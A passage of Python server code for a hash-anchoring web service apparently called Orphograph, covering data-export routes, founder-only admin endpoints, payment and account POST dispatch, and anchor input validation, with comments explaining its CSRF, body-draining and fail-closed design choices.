            anchors = _list_anchors_for_email(email, limit=10000)
            csv_body = _anchors_to_csv(anchors)
            body = csv_body.encode("utf-8")
            ts = datetime.now(timezone.utc).strftime("%Y%m%d")
            filename = f"orphograph_anchors_{ts}.csv"
            self.send_response(200)
            self.send_header("Content-Type", "text/csv; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Content-Disposition", f'attachment; filename="{filename}"')
            self.send_header("Cache-Control", "no-store")
            _security_headers(self)
            self.end_headers()
            self.wfile.write(body)
            return
        if path == "/api/me/anchors.jsonld":
            # JSON-LD vault export in a C2PA-compatible shape: each anchor
            # is a CreativeWork attested by a TimeStamp activity that
            # references its Bitcoin commitment and the issuing office.
            # Downstream verifiers built against C2PA's JSON-LD vocabulary
            # can ingest this directly.
            email = self._session_email()
            if not email:
                _json_response(self, 401, {"error": "not authenticated"})
                return
            anchors = _list_anchors_for_email(email, limit=10000)
            site = os.environ.get("SITE_URL", "https://orphograph.com").rstrip("/")
            graph = []
            for rec in anchors:
                rid = rec.get("receipt_id", "")
                created = rec.get("created_at", "")
                pinned = rec.get("btc_pinned_at") or None
                node: dict = {
                    "@type": "CreativeWork",
                    "@id": f"{site}/r/{rid}",
                    "identifier": rid,
                    "sha256": rec.get("hash_hex"),
                    "dateCreated": created,
                    "additionalType": "https://orphograph.com/vocab#anchored-fingerprint",
                    "potentialAction": {
                        "@type": "VerifyAction",
                        "target": f"{site}/r/{rid}",
                        "name": "Verify against the Bitcoin chain",
                    },
                }
                if rec.get("sha512_hex"):
                    node["sha512"] = rec["sha512_hex"]
                if rec.get("client_label"):
                    node["name"] = rec["client_label"]
                if rec.get("c2pa_manifest_hash"):
                    node["c2paManifestHash"] = rec["c2pa_manifest_hash"]
                if pinned:
                    node["bitcoinCommittedAt"] = pinned
                    node["pinnedCalendars"] = int(rec.get("pinned_count", 0))
                    node["totalCalendars"] = int(rec.get("pinned_total", rec.get("calendars_total", 0)))
                graph.append(node)
            doc = {
                "@context": {
                    "@vocab": "https://schema.org/",
                    "sha256": "https://orphograph.com/vocab#sha256",
                    "sha512": "https://orphograph.com/vocab#sha512",
                    "c2paManifestHash": "https://orphograph.com/vocab#c2paManifestHash",
                    "bitcoinCommittedAt": "https://orphograph.com/vocab#bitcoinCommittedAt",
                    "pinnedCalendars": "https://orphograph.com/vocab#pinnedCalendars",
                    "totalCalendars": "https://orphograph.com/vocab#totalCalendars",
                },
                "@type": "Collection",
                "name": "Orphograph receipt vault",
                "publisher": {
                    "@type": "Organization",
                    "name": "Orphograph",
                    "url": site,
                },
                "dateModified": datetime.now(timezone.utc).isoformat(timespec="seconds"),
                "size": len(graph),
                "hasPart": graph,
            }
            body = json.dumps(doc, indent=2).encode("utf-8")
            ts = datetime.now(timezone.utc).strftime("%Y%m%d")
            filename = f"orphograph_vault_{ts}.jsonld"
            self.send_response(200)
            self.send_header("Content-Type", "application/ld+json; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Content-Disposition", f'attachment; filename="{filename}"')
            self.send_header("Cache-Control", "no-store")
            _security_headers(self)
            self.end_headers()
            self.wfile.write(body)
            return
        if path == "/api/me/export":
            email = self._session_email()
            if not email:
                _json_response(self, 401, {"error": "not authenticated"})
                return
            _json_response(self, 200, gdpr.export_for_email(email))
            return
        if path == "/api/unsubscribe":
            # GET — render confirmation page. RFC 8058 also accepts POST
            # for one-click via List-Unsubscribe-Post header.
            self._handle_unsubscribe_get()
            return
        if path == "/api/waitlist/confirm":
            # The link in the waitlist confirmation email. GET only shows the
            # button; the button's POST confirms.
            self._handle_waitlist_confirm_get()
            return
        if path == "/api/founder/payout-status":
            # Founder-only — hot BTC balance + sweep recommendation.
            # Gated by ORPHO_FOUNDER_TOKEN env var (shared-secret in header).
            self._handle_payout_status()
            return
        if path == "/api/founder/metrics":
            # Founder-only — revenue metrics (MRR, ARR, churn, LTV).
            # Gated by ORPHO_FOUNDER_TOKEN env var (shared-secret in header).
            self._handle_founder_metrics()
            return
        if path.startswith("/api/founder/customer"):
            # Founder-only — customer lookup by email.
            self._handle_founder_customer_lookup()
            return
        if path == "/api/founder/admin/toggles":
            # Founder-only — view operational admin toggles (maintenance, checkout, anchoring).
            self._handle_founder_admin_toggles()
            return
        if path == "/api/founder/morning-summary":
            # Founder-only — aggregated one-call snapshot (health + revenue + pending feedback).
            # Designed for the login-trigger morning-check script.
            self._handle_founder_morning_summary()
            return
        if path == "/api/founder/funnel":
            # Founder-only — analytics funnel rollup from data/events.jsonl.
            self._handle_founder_funnel()
            return
        if path in ("/affiliate", "/affiliate/"):
            # The account-level affiliate program is retired (2026-09-27)
            # and never had a page. Old links to /affiliate land on the
            # account page rather than a 404. 302 (temporary) so the URL
            # can be reused without a cached 301 getting in the way.
            self.send_response(302)
            self.send_header("Location", "/account")
            self.send_header("Content-Length", "0")
            _security_headers(self)
            self.end_headers()
            return
        if path in ("/pay/success", "/pay/success.html"):
            # Post-payment landing for the NOWPayments success_url redirect.
            _serve_static(self, "/pay/success.html")
            return
        # /docs/mcp is the URL developers reach for when they are already in
        # the docs, but the canonical MCP page is /mcp and has been since it
        # shipped. Two pages describing one product drift apart, so this is a
        # redirect rather than a second page — same reasoning as the private-
        # path rule below: one canonical set of claim wording, never two.
        if path in ("/contact", "/contact.html"):
            self.send_response(301)
            self.send_header("Location", "/support")
            self.send_header("Content-Length", "0")
            _security_headers(self)
            self.end_headers()
            return
        if path in ("/docs/mcp", "/docs/mcp.html"):
            self.send_response(301)
            self.send_header("Location", "/mcp")
            self.send_header("Content-Length", "0")
            _security_headers(self)
            self.end_headers()
            return
        # RFC 9116 — security.txt. Served explicitly so the Content-Type
        # is unambiguous (text/plain; charset=utf-8) and so the path is
        # never refused by the static-handler's suffix allowlist. The
        # short-URL form /security.txt 301-redirects to the canonical
        # /.well-known/security.txt per RFC 9116 §3.
        if path == "/security.txt":
            self.send_response(301)
            self.send_header("Location", "/.well-known/security.txt")
            self.send_header("Content-Length", "0")
            _security_headers(self)
            self.end_headers()
            return
        if path == "/.well-known/security.txt":
            try:
                body_bytes = (WEB_DIR / ".well-known" / "security.txt").read_bytes()
            except OSError:
                self.send_error(404, "Not found")
                return
            self.send_response(200)
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.send_header("Content-Length", str(len(body_bytes)))
            self.send_header("Cache-Control", "public, max-age=3600")
            _security_headers(self)
            self.end_headers()
            self.wfile.write(body_bytes)
            return
        # SEO discoverability — sitemap.xml and robots.txt are served
        # explicitly with the correct Content-Type and a 1h cache. The
        # files live in web/; we bypass the generic static handler so
        # the response shape (and Content-Type) is unambiguous.
        if path == "/api/standing-record":
            _json_response(self, 200, {"anchors": _list_weekly_anchors()})
            return
        if path in ("/sitemap.xml", "/robots.txt"):
            try:
                rel = path.lstrip("/")
                body_bytes = (WEB_DIR / rel).read_bytes()
            except OSError:
                self.send_error(404, "Not found")
                return
            content_type = (
                "application/xml; charset=utf-8"
                if path == "/sitemap.xml"
                else "text/plain; charset=utf-8"
            )
            self.send_response(200)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(body_bytes)))
            self.send_header("Cache-Control", "public, max-age=3600")
            _security_headers(self)
            self.end_headers()
            self.wfile.write(body_bytes)
            return
        # Agent discoverability — /llms.txt (the agent-readable site summary)
        # and the MCP server card at /.well-known/mcp/server-card.json. Served
        # explicitly (same pattern as security.txt / robots.txt above) so the
        # Content-Type is unambiguous and the dotted .well-known path never
        # depends on the generic static handler's resolution rules. Both files
        # live in web/; this route is purely additive.
        if path in ("/llms.txt", "/.well-known/mcp/server-card.json"):
            try:
                body_bytes = (WEB_DIR / path.lstrip("/")).read_bytes()
            except OSError:
                self.send_error(404, "Not found")
                return
            content_type = (
                "application/json; charset=utf-8"
                if path.endswith(".json")
                else "text/plain; charset=utf-8"
            )
            self.send_response(200)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(body_bytes)))
            self.send_header("Cache-Control", "public, max-age=3600")
            _security_headers(self)
            self.end_headers()
            self.wfile.write(body_bytes)
            return
        if path == "/openapi.json":
            # Byte-identical to the file unless the Base rail is offered.
            # Then one field, from pay_to(), is added. The file itself never
            # stores a pay-to address; deploy configuration does.
            raw = (WEB_DIR / "openapi.json").read_bytes()
            offered = not (ORPHO_DISABLE_ANCHORING or ORPHO_MAINTENANCE_MODE) and x402.configured()
            if not offered:
                self.send_response(200)
                self.send_header("Content-Type", "application/json; charset=utf-8")
                self.send_header("Content-Length", str(len(raw)))
                self.send_header("Cache-Control", "public, max-age=3600")
                _security_headers(self)
                self.end_headers()
                if not self._is_head():
                    self.wfile.write(raw)
                return
            spec = json.loads(raw)
            spec.setdefault("info", {})["x-base-pay-to"] = x402.pay_to()
            _json_response(self, 200, spec)
            return
        _serve_static(self, path)

    # Third-party callers we do not control. Both verify a provider signature
    # over the raw body, which is a stronger check than content-type, so they
    # are exempt from the gate below rather than being made to conform.
    _CT_EXEMPT_POST_PATHS = (
        # Signature-verified third-party callers. Both fail closed with 503
        # when their secret is unset and reject on signature mismatch, which
        # is a stronger check than a content type.
        "/api/stripe/webhook",
        "/api/nowpayments/webhook",
        # RFC 8058 one-click unsubscribe. Gmail / Yahoo / Microsoft POST here
        # with `Content-Type: application/x-www-form-urlencoded` and a body of
        # `List-Unsubscribe=One-Click` -- that is the SPEC, not a client we can
        # change, and mailer.py advertises it on every non-transactional send.
        # Gating it answered 415, so the opt-out silently vanished and the mail
        # kept going: a deliverability and bulk-sender-compliance failure, not
        # a cosmetic one. Safe to exempt because the handler takes the address
        # from the QUERY STRING and ignores the body entirely, so there is
        # nothing in the body to forge; the worst a forged call achieves is
        # unsubscribing an address the attacker already knows.
        "/api/unsubscribe",
    )

    # The three content types a cross-origin HTML form can produce, plus an
    # absent header, are CORS "simple requests": they reach the server with NO
    # preflight. Every POST body here is JSON (nothing parses form encoding),
    # and `application/json` is NOT simple, so requiring it forces a preflight
    # that no CORS policy on this origin answers. That is what makes a forged
    # cross-origin POST fail at the door.
    def _reject_non_json_post(self) -> bool:
        """True if the request was rejected. Blocks cross-origin form forgery.

        Session-authenticated endpoints were already covered by the session
        cookie's SameSite=Lax. This closes the UNAUTHENTICATED ones, where
        SameSite has nothing to act on: /api/waitlist and /api/event feed the
        demand and funnel numbers this project makes decisions from, and
        /api/auth/email-link sends mail. Forging those from visitors' browsers
        also borrows their IPs, which is precisely how the per-IP rate limits
        get walked around.

        Note the trailing case: a MISSING Content-Type is also a simple
        request (a cross-origin fetch with an untyped Blob sends none), so
        rejecting only the three form enctypes would leave the hole open.
        Every documented example, the MCP server and both SDKs already send
        `application/json`, so requiring it breaks no published contract.
        """
        path = self.path.split("?", 1)[0]
        # Exact match only. A `startswith` here would exempt
        # /api/stripe/webhookANYTHING as well; nothing routes such a path
        # today, but an exemption list should not widen on its own.
        if path in self._CT_EXEMPT_POST_PATHS:
            return False
        if not path.startswith("/api/"):
            return False
        # BODYLESS POSTS ARE EXEMPT, and this is load-bearing rather than a
        # convenience. The forgery vector needs a BODY to smuggle -- an empty
        # request has nothing to parse. Meanwhile three shipped clients post
        # with no body and no header at all: account.js sign-out and
        # logout-all, and statusbar.js sign-out. Requiring the header
        # unconditionally would have 415'd every sign-out in production.
        # Those endpoints are session-authenticated anyway, so SameSite=Lax
        # already keeps a cross-site POST from carrying the cookie they act on.
        #
        # An unparseable or absent Content-Length also falls through here on
        # purpose -- which includes `Transfer-Encoding: chunked`. That is safe
        # only because of a real invariant, stated so it is not rediscovered:
        # EVERY handler sizes its body via _read_content_length and reads
        # nothing it did not size, so a chunked POST is answered 400 and writes
        # nothing. A body the server will not read is not a delivery mechanism.
        # If a handler ever learns to stream a chunked body, this branch stops
        # being safe and the gate must size such requests instead.
        try:
            declared = int(self.headers.get("Content-Length") or 0)
        except (TypeError, ValueError):
            return False
        if declared <= 0:
            return False
        ctype = (self.headers.get("Content-Type") or "").split(";", 1)[0].strip().lower()
        if ctype == "application/json":
            return False
        self._drain_request_body()
        _json_response(self, 415, {
            "error": "unsupported media type",
            "detail": "POST bodies must be sent as Content-Type: application/json",
        })
        return True

    def _drain_request_body(self, max_bytes: int = MAX_BODY_BYTES) -> int:
        """Read and discard a bounded request body before answering an error.

        Returns the number of bytes consumed (for tests; callers ignore it).

        WHY THIS EXISTS, and why it is not optional on any refusal path. This
        is HTTP/1.0: the socket closes after the response. Closing a socket
        that still holds UNREAD received data makes the kernel send RST instead
        of FIN, and an RST can discard the response the client has not read
        yet. The client then sees ECONNRESET / a broken pipe / a proxy 502
        instead of the status we actually sent — an actionable refusal turned
        into an opaque network error.

        SIZE IS IRRELEVANT. A body small enough to already sit in the kernel
        receive buffer is exactly the case that produces the RST, because those
        are the bytes that are unread at close. MAX_BODY_BYTES is 4096, so
        every body we ever accept is in that class.

        Bounded by MAX_BODY_BYTES so a large declared body is not read on our
        dime; a client that declared more than we will read gets the same RST,
        but it also gets no service, which is the trade the cap is making.
        """
        try:
            declared = int(self.headers.get("Content-Length") or 0)
        except (TypeError, ValueError):
            return 0
        to_drain = min(max(declared, 0), max_bytes)
        if to_drain <= 0:
            return 0
        try:
            return len(self.rfile.read(to_drain) or b"")
        except (OSError, ValueError):
            return 0

    def _refuse_retired_l402(self, max_bytes: int = MAX_BODY_BYTES) -> bool:
        """True if the request carried an L402 credential and was answered 410.

        `max_bytes` is the calling route's own body cap: drained only to
        MAX_BODY_BYTES, a large folder or batch body left unread data at
        close, the close became an RST, and the client saw a reset instead of
        this 410 (bundle review round 1). It reads no more than the route
        itself would.

        Called first on every anchor endpoint, while lightning.LIGHTNING_RETIRED
        holds. FIRST because the anchor handler spends a pack credit, and checks
        and settles an x402 payment, before the place where it used to read
        the L402 header: refusing any later would charge for a request that is
        refused. It reads nothing of the credential either, since parsing a
        macaroon creates the rail's secret file and the spent set is the rail's
        own state; a retired rail touches neither.

        The scheme is matched without regard to case, as HTTP auth schemes
        are. The armed code matched only "L402 ", so a lowercase credential
        used to fall through to the free tier or to x402 and be silently
        ignored, which is the one thing a retired credential must not be.
        """
        if not lightning.LIGHTNING_RETIRED:
            return False
        # Every Authorization line, not the first: headers.get() returns only
        # the first, so `Bearer x` then `L402 ...` beside an x402 payment used
        # to settle and anchor (bundle review round 2).
        schemes = [v.strip().split(None, 1)[:1] for v in (self.headers.get_all("Authorization") or [])]
        if not any(s and s[0].lower() == "l402" for s in schemes):
            return False
        self._drain_request_body(max_bytes)
        _json_response(self, 410, _LIGHTNING_RETIRED_ANCHOR)
        return True

    def _anchor_payload(self, max_bytes: int):
        """Parse untrusted anchor input before charging any allowance."""
        # credit_refunded / max_bytes: keys these 400s carried before
        # validation moved ahead of charging. Nothing is charged yet here.
        length = _read_content_length(self)
        if length <= 0 or length > max_bytes:
            _json_response(self, 400, {"error": "invalid body size",
                                       "max_bytes": max_bytes, "credit_refunded": False})
            return None
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (UnicodeDecodeError, ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON", "credit_refunded": False})
            return None
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be a JSON object"})
            return None
        return payload

    @staticmethod
    def _anchor_input_error(payload: dict, *, hash_required: bool = False):
        """Validate types and digest values before paid/free accounting."""
        types = {
            "client_label": str, "notify_email": str, "sha512_hex": str,
            "c2pa_manifest_hash": str, "hardware_attestation": dict,
            "zk_proof": dict, "attestation": dict, "metadata": dict,
            "private": bool, "paths_public": bool,
        }
        for field, want in types.items():
            value = payload.get(field)
            if value is not None and not isinstance(value, want):
                return f"{field} must be {want.__name__}"
        digests = {"sha512_hex": 128, "c2pa_manifest_hash": 64}
        if hash_required:
            digests["hash_hex"] = 64
        for field, size in digests.items():
            value = payload.get(field)
            if value is None and field != "hash_hex":
                continue
            if (not isinstance(value, str) or
                    re.fullmatch(r"[0-9a-f]{" + str(size) + r"}", value.strip().lower()) is None):
                return f"{field} must be {size} lowercase hex characters"
        return None

    def _optional_typed(self, payload: dict, field: str, want: type, label: str):
        """Read an OPTIONAL structured field, or 400 if it is present with the
        wrong type. Returns (value_or_None, handled) — `handled` True means a
        response has already been sent and the caller must return.

        2026-08-25 audit: these three fields used to be read as
        `payload.get(f) if isinstance(payload.get(f), T) else None`, which
        SILENTLY dropped a wrong-typed value. A client sending
        `c2pa_manifest_hash: 12345` got a 200 and a receipt with no binding and
        never learned that the binding it asked for does not exist — while the
        same field sent as a malformed STRING was correctly rejected with 400.
        Silent data loss on a trust product is worse than a loud refusal, and
        the inconsistency was the tell. JSON null and an absent key both still
        mean "not supplied" and are accepted.
        """
        if field not in payload or payload[field] is None:
            return None, False
        value = payload[field]
        # bool is a subclass of int; it is never a valid value for these.
        if isinstance(value, want) and not isinstance(value, bool):
            return value, False
        _json_response(self, 400, {
            "error": f"{field} must be {label} when supplied",
            "detail": "omit the field, or send null, if you have no value for it",
        })
        return None, True

    @staticmethod
    def _paid_anchor_available() -> bool:
        return not (ORPHO_DISABLE_ANCHORING or ORPHO_MAINTENANCE_MODE) and x402.configured()

    def _paid_anchor_quote(self) -> None:
        # Do not interpret these bytes, but drain a small well-framed body to
        # avoid losing the quote to a TCP reset. A delayed/incomplete,
        # ambiguous or oversized body is never read indefinitely or handled
        # as a second request on this connection.
        self.close_connection = True
        lengths = self.headers.get_all("Content-Length") or []
        if (len(lengths) == 1 and re.fullmatch(r"[0-9]{1,10}", lengths[0])
                and 0 < int(lengths[0]) <= MAX_BODY_BYTES
                and "Transfer-Encoding" not in self.headers and not self.headers.get("Expect")):
            old_timeout = self.connection.gettimeout()
            try:
                deadline = time.monotonic() + 0.75
                remaining = int(lengths[0])
                while remaining:
                    budget = deadline - time.monotonic()
                    if budget <= 0:
                        break
                    self.connection.settimeout(budget)
                    try:
                        part = self.rfile.read1(remaining)
                    except OSError:
                        break
                    if not part:
                        break
                    remaining -= len(part)
            finally:
                self.connection.settimeout(old_timeout)
        headers = (("Connection", "close"),)
        if not self._paid_anchor_available():
            _json_response(self, 503, {"error": "x402 paid anchors are unavailable"}, headers=headers)
            return
        if self.command == "POST" and self._paid_anchor_has_alternate_auth():
            _json_response(self, 400, {"error": "paid anchor accepts only anonymous x402 v2 requests"},
                           headers=headers)
            return
        required = x402.build_payment_required_body(
            _anchor_resource_url(_PAID_ANCHOR_PATH), error="one public anchor requires x402 payment",
            paid_only=True)
        _json_response(self, 402, required, headers=headers + ((
            x402.PAYMENT_REQUIRED_HEADER, x402.encode_payment_required_header(required)),))

    def _paid_anchor_has_alternate_auth(self) -> bool:
        return (any(name in self.headers for name in (
                "X-Pack-Token", "X-Orpho-Api-Key", "Authorization", x402.X_PAYMENT_HEADER))
                or any(re.search(r"(?:^|;)\s*(?:__Host-)?orpho_sid\s*=", value)
                       for value in self.headers.get_all("Cookie", [])))

    def _proof_reserve(self, proof, payer, ident, *, existing=False):
        try:
            previous = proof.reserve(payer, ident, existing=existing)
            if previous and not existing:
                _json_response(self, 200, proof.finish(previous, True))
                return False
            return True
        except proofs.Conflict as exc:
            _json_response(self, 409, {"error": str(exc)})
        except (OSError, ValueError, proofs.sqlite3.Error):
            _json_response(self, 503, {"error": "record unavailable",
                                       "retry_same_authorization": True})
        return False

    def _proof_finish(self, proof, receipt, settlement, replay):
        try:
            body = proof.finish(receipt, replay)
        except (OSError, ValueError, proofs.sqlite3.Error):
            return _json_response(self, 503, {"error": "record unavailable",
                                              "retry_same_authorization": True})
        header = {k: v for k, v in settlement.items() if k != "receipt_id"}
        return _json_response(self, 200, body, headers=(
            (x402.PAYMENT_RESPONSE_HEADER, x402.encode_payment_response_header(header)),))

    def do_POST(self):  # noqa: N802
        delivery = self.path == "/api/delivery-proof/paid"
        if delivery and not proofs.enabled():
            self._drain_request_body(proofs.dp.MAX_BYTES)
            return _json_response(self, 404, {"error": "not found"})
        if self._handle_hosted_mcp():
            return
        if self._handle_a2a_public():
            return
        if self.path.split("?", 1)[0] == "/chatgpt/mcp":
            self._handle_chatgpt_readonly()
            return
        # BEFORE the content-type gate, deliberately. A retired endpoint that
        # answered 415 to a CORS-simple POST would be saying "wrong type" —
        # i.e. "send the right one and I will serve you". There is nothing
        # behind these paths any more, and every spelling must say so.
        #
        # The body is drained FIRST, exactly as the 415 path does. Answering a
        # POST without reading its body closes the socket with unread data,
        # which makes the kernel send RST and can destroy the 410 before the
        # client reads it — so the caller sees a connection reset instead of
        # being told the endpoint is gone. Cached copies of the old v2.js and
        # app.js still POST here from browsers that have not revalidated.
        if _is_retired_btc_path(self.path.split("?", 1)[0]):
            self._drain_request_body()
            self.send_error(410, _RETIRED_BTC_MESSAGE)
            return
        # The retired Lightning quote, for the same reasons and in the same
        # place: before the content-type gate, body drained first. JSON, not
        # an error page, because its only callers are API clients.
        if lightning.LIGHTNING_RETIRED and self.path.split("?", 1)[0] == "/api/ln/quote":
            self._drain_request_body()
            _json_response(self, 410, _LIGHTNING_RETIRED)
            return
        # Public anonymous discovery is body-independent. Anything carrying
        # a v2 payment header takes the original JSON and paid-input gates.
        if (self.path == "/api/anchor/paid"
                and x402.PAYMENT_SIGNATURE_HEADER not in self.headers):
            self._paid_anchor_quote()
            return
        if self._reject_non_json_post():
            return
        if self.path == "/api/stripe/webhook":
            self._handle_stripe_webhook()
            return
        if self.path == "/api/stripe/checkout":
            self._handle_stripe_checkout()
            return
        if self.path == "/api/nowpayments/webhook":
            self._handle_nowpayments_webhook()
            return
        if self.path == "/api/nowpayments/create":
            self._handle_nowpayments_create()
            return
        if self.path == "/api/xrpl/invoice" and xrpl_pay.armed():
            self._handle_xrpl_invoice_create()
            return
        # Maintenance mode: block user-facing requests but allow critical ops
        if ORPHO_MAINTENANCE_MODE:
            _json_response(self, 503, {
                "error": "service unavailable",
                "detail": "Server undergoing maintenance. We'll be back shortly.",
            })
            return
        if self.path == "/api/auth/email-link":
            self._handle_request_email_link()
            return
        if self.path == "/api/auth/signout":
            self._handle_signout()
            return
        if self.path == "/api/me/logout-all":
            self._handle_logout_all()
            return
        if self.path == "/api/me/delete":
            self._handle_account_delete()
            return
        if self.path == "/api/me/cancel-subscription":
            self._handle_cancel_subscription()
            return
        if self.path == "/api/me/reactivate-subscription":
            self._handle_reactivate_subscription()
            return
        if self.path == "/api/me/api-key":
            self._handle_issue_api_key()
            return
        if self.path.startswith("/api/me/receipt/") and self.path.endswith("/privacy"):
            self._handle_toggle_receipt_privacy()
            return
        if self.path == "/api/me/team/create":
            self._handle_team_create()
            return
        if self.path == "/api/me/team/invite":
            self._handle_team_invite()
            return
        if self.path == "/api/me/team/redeem":
            self._handle_team_redeem()
            return
        if self.path == "/api/me/team/remove":
            self._handle_team_remove()
            return
        if self.path == "/api/me/team/leave":
            self._handle_team_leave()
            return
        if self.path == "/api/me/api-key/revoke":
            self._handle_revoke_api_key()
            return
        if self.path == "/api/me/webhooks":
            self._handle_webhook_register()
            return
        if self.path == "/api/me/webhooks/delete":
            self._handle_webhook_delete()
            return
        if self.path == "/api/me/refund-request":
            self._handle_refund_request()
            return
        if self.path == "/api/recover":
            self._handle_recover_payment()
            return
        if self.path == "/api/pack/recover":
            self._handle_pack_recover()
            return
        if self.path == "/api/me/affiliate/payout":
            self._handle_affiliate_payout()
            return
        if self.path == "/api/waitlist":
            self._handle_waitlist()
            return
        if self.path.startswith("/api/unsubscribe"):
            self._handle_unsubscribe_post()
            return
        # The confirm button carries its token in the query string, as the
        # unsubscribe button carries its address, so match the path alone.
        path = self.path.split("?", 1)[0]
        if path == "/api/waitlist/confirm":
            self._handle_waitlist_confirm_post()
            return
        if self.path == "/api/event":
            self._handle_event()
            return
        if self.path == "/api/anchor/batch":
            self._handle_anchor_batch()
            return
        if self.path == "/api/anchor_folder":
            self._handle_anchor_folder()
            return
        if self.path == "/api/ln/quote":
            self._handle_ln_quote()
            return
        # Literal dispatch, in the two shapes scripts/enumerate_surface.py
        # reads (`path == "..."` and `path != "..."`). The candidate's
        # `self.path not in (_SINGLE_ANCHOR_PATH, _PAID_ANCHOR_PATH)` plus
        # `paid_only = self.path == _PAID_ANCHOR_PATH` hid both anchor routes
        # from the route enumeration and failed its shape oracle (three
        # route-sweep tests). The literals must equal _SINGLE_ANCHOR_PATH and
        # _PAID_ANCHOR_PATH; tests/test_x402_followups.py pins that.
        paid_only = self.path == "/api/anchor/paid" or delivery
        if not paid_only and self.path != "/api/anchor":
            self.send_error(404, "not found")
            return
        if not paid_only and self._refuse_retired_l402():
            return
        # Admin toggle: disable anchoring if external services are down
        if ORPHO_DISABLE_ANCHORING:
            _json_response(self, 503, {
                "error": "anchoring temporarily unavailable",
                "detail": "Calendar service unavailable. Anchoring is temporarily disabled.",
            })
            return
        if paid_only:
            if not x402.configured():
                _json_response(self, 503, {"error": "x402 paid anchors are unavailable"})
                return
            # This route is deliberately anonymous and public-only. Reject
            # even invalid alternate credentials before any credit, session,
            # subscription or free-tier bookkeeping can happen.
            if self._paid_anchor_has_alternate_auth():
                _json_response(self, 400, {
                    "error": "paid anchor accepts only anonymous x402 v2 requests"})
                return
        if delivery:
            self.close_connection = True
            length = _read_content_length(self)
            if (len(self.headers.get_all("Content-Length") or []) != 1
                    or "Transfer-Encoding" in self.headers or not 0 < length <= proofs.dp.MAX_BYTES
                    or len(self.headers.get_all(x402.PAYMENT_SIGNATURE_HEADER) or []) > 1):
                return _json_response(self, 400, {"error": "MALFORMED_REQUEST"})
            allowed, retry = _status_limiter.check("proof:" + self._client_key())
            if not allowed:
                return _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            try:
                proof = proofs.Proof(self.rfile.read(length))
            except proofs.dp.Invalid as exc:
                code = "UNSUPPORTED_SCHEMA_VERSION" if str(exc) == "UNSUPPORTED_SCHEMA_VERSION" else "MALFORMED_REQUEST"
                return _json_response(self, 400, {"error": code})
            if x402.PAYMENT_SIGNATURE_HEADER not in self.headers:
                url = _anchor_resource_url(proofs.PAID)
                quote = {"x402Version": 2, "resource": {"url": url,
                         "description": "One advisory delivery check and record anchor",
                         "mimeType": "application/json"},
                         "accepts": [x402.build_payment_requirements(url)]}
                return _json_response(self, 402, quote, headers=(
                    (x402.PAYMENT_REQUIRED_HEADER, x402.encode_payment_required_header(quote)),))
            # Only this commitment enters request_digest. Freeze the first verdict
            # after payer verification and anchor its salted record instead.
            with proof.lock:
                return self._process_anchor({"hash_hex": proof.request}, paid_only, proof)
        return self._process_anchor(self._anchor_payload(MAX_BODY_BYTES), paid_only)

    def _process_anchor(self, payload, paid_only, proof=None):
        delivery = proof is not None
        if payload is None:
            return
        error = self._anchor_input_error(payload, hash_required=True)
        if error:
            _json_response(self, 400, {"error": error})
            return
        if paid_only:
            if payload.keys() - _PAID_ANCHOR_FIELDS:
                _json_response(self, 400, {
                    "error": "paid anchor requires a public single digest",
                    "accepted_fields": sorted(_PAID_ANCHOR_FIELDS)})
                return
        pack_token = self.headers.get("X-Pack-Token", "").strip()
        pack_consumed = False
        pack_remaining = 0
        if pack_token:
            pack_consumed, pack_remaining = credits.consume_credit(pack_token)
        # L402 Lightning payment: `Authorization: L402 <macaroon>:<preimage>`.
        # A valid, settled, UNSPENT credential buys exactly one anchor — the
        # agent-pays path (docs/LIGHTNING_L402.md). An invalid attempt fails
        # loudly with 401; it never silently falls through to the free tier.
        # Reached only while the rail is armed; retired, _refuse_retired_l402
        # answered 410 at the top of this route.
        ln_payment_hash = None
        auth_header = self.headers.get("Authorization", "").strip()
        if not pack_consumed and auth_header.startswith("L402 "):
            ln_payment_hash, ln_err = lightning.verify_l402(auth_header)
            if ln_payment_hash is None:
                _json_response(self, 401, {"error": f"L402 rejected: {ln_err}"})
                return
            # Fast reject only. The BINDING single-use decision is the
            # atomic lightning.claim() immediately before the anchor below;
            # this check just saves obvious replays the work. It used to BE
            # the decision, 176 lines and five calendar submissions before
            # mark_spent, on a threading server — eight concurrent requests
            # with one paid credential produced eight receipts.
            try:
                already_spent = lightning.is_spent(ln_payment_hash)
            except lightning.SpentSetUnavailable as e:
                _json_response(self, 503, {
                    "error": "cannot verify L402 credential freshness",
                    "detail": f"the spent-credential ledger is unreadable: {e}",
                    "hint": "this is an office-side fault; nothing was "
                            "charged and no anchor was made. Retry shortly."})
                return
            if already_spent:
                _json_response(self, 401, {
                    "error": "L402 rejected: credential already spent",
                    "hint": "each payment buys exactly one anchor — request "
                            "a new quote at POST /api/ln/quote"})
                return
        # Subscription and private-receipt checks come BEFORE any payment
        # step: they need no facilitator, and a request they will refuse
        # must never be charged first (review of a2d37d2, 2026-09-30:
        # `private: true` from a non-subscriber was settled, then refused
        # with a body that said nothing about the charge).
        # API key path: alternative to session cookie / pack token. The key
        # owner must have an active subscription for the key to bypass limits.
        api_key = self.headers.get("X-Orpho-Api-Key", "").strip()
        api_key_email = api_keys.email_for_key(api_key) if api_key else None
        api_key_active = bool(api_key_email and _subscription_active_for(api_key_email))
        # Authenticated subscribers bypass the free-tier rate limit.
        subscriber_email = None if paid_only else (
            api_key_email or (self._session_email() if not pack_consumed else None))
        subscription_active = False if paid_only else (
            api_key_active or _subscription_active_for(subscriber_email))
        # Private receipts: subscriber-only feature. Anonymous and pack-only
        # anchors cannot be marked private (no owner_id to gate by).
        #
        # FAIL CLOSED. This used to be `bool(...) and subscription_active`,
        # which silently PUBLISHED a receipt the caller had explicitly asked
        # to keep private — no error, no warning, nothing in the response.
        # Publishing is not undoable; retrying without `private` costs the
        # caller one line. So when the request cannot be honoured we decline
        # to anchor at all and say why.
        #
        # One exception, read-only: the identical-request redemption of a
        # HELD x402 payment that was charged with `private` (so this gate
        # passed at charge time). Re-checking the subscription now stranded
        # it for good once the subscription lapsed (review of ca45f33).
        x402_held_private_owner = ""
